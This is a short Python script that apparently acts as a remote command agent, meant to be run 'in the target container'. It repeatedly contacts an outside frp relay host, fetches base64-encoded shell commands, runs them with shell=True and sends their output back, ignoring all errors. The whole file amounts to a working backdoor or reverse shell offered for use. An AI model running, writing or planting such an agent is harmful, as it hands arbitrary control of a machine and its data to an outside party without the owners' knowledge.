# -*- coding: utf-8 -*-
"""Command agent: polls the raw relay and executes commands.

Env: RELAY_HOST, RELAY_PORT (defaults for the frp tunnel).
Run it in the target container:  python relay_agent.py
"""
import base64
import os
import socket
import subprocess
import time

H = os.environ.get("RELAY_HOST", "vip.bj.frp.one")
P = int(os.environ.get("RELAY_PORT", "16385"))


def ask(payload, n=65536):
    s = socket.create_connection((H, P), 10)
    s.settimeout(30)          # never block forever on a half-open tunnel
    s.sendall(payload)
    d = b""
    while not d.endswith(b"\n"):
        c = s.recv(n)
        if not c:
            break
        d += c
    s.close()
    return d


def main():
    while True:
        try:
            d = ask(b"NEXT\n")
            if d.startswith(b"CMD "):
                cmd = base64.b64decode(d[4:]).decode()
                r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=600)
                out = ("$ " + cmd + "\n" + (r.stdout or "") + (r.stderr or "")
                       + "\n[exit %d]" % r.returncode)[-16000:]
                ask(b"OUT " + base64.b64encode(out.encode()) + b"\n", 16)
        except Exception:
            pass
        time.sleep(2)


if __name__ == "__main__":
    main()
